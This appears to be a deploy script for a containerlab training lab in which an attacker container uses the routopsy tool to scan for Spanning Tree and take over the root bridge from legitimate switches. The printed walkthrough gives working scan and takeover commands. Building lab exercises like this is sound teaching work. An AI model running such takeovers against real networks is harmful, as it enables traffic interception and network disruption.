#!/usr/bin/env bash
# Deploy the STP root-takeover lab. The switches are Linux kernel bridges with
# STP enabled, created inside the container netns by the topology's exec:
# blocks. The attacker node uses the routopsy image (build it first:
#   docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
# ).
set -euo pipefail
cd "$(dirname "$0")"

sudo containerlab deploy -t stp.clab.yml

cat <<'EOF'

Lab up. sw2 (priority 28672) is the legitimate root; sw1 is 32768. An attacker
hangs off sw1, a host behind sw2.

Confirm the starting tree (both switches should cite sw2 as root), then attack:

  # Starting root on each switch (expect sw2's Bridge ID, prio 7000 hex):
  sudo docker exec clab-routopsystp-sw1 cat /sys/class/net/br0/bridge/root_id
  sudo docker exec clab-routopsystp-sw2 cat /sys/class/net/br0/bridge/root_id

  # Recon from the attacker foothold:
  sudo docker exec clab-routopsystp-attacker routopsy --stp-scan --interface eth1 --scan-timeout 8

  # Take over the root bridge (priority 0):
  sudo docker exec clab-routopsystp-attacker routopsy --stp-takeover --interface eth1 --scan-timeout 20

  # Both switches should now cite the attacker's Bridge ID (prio 0000) as root:
  sudo docker exec clab-routopsystp-sw1 cat /sys/class/net/br0/bridge/root_id
  sudo docker exec clab-routopsystp-sw2 cat /sys/class/net/br0/bridge/root_id

Tear down with ./destroy.sh
EOF
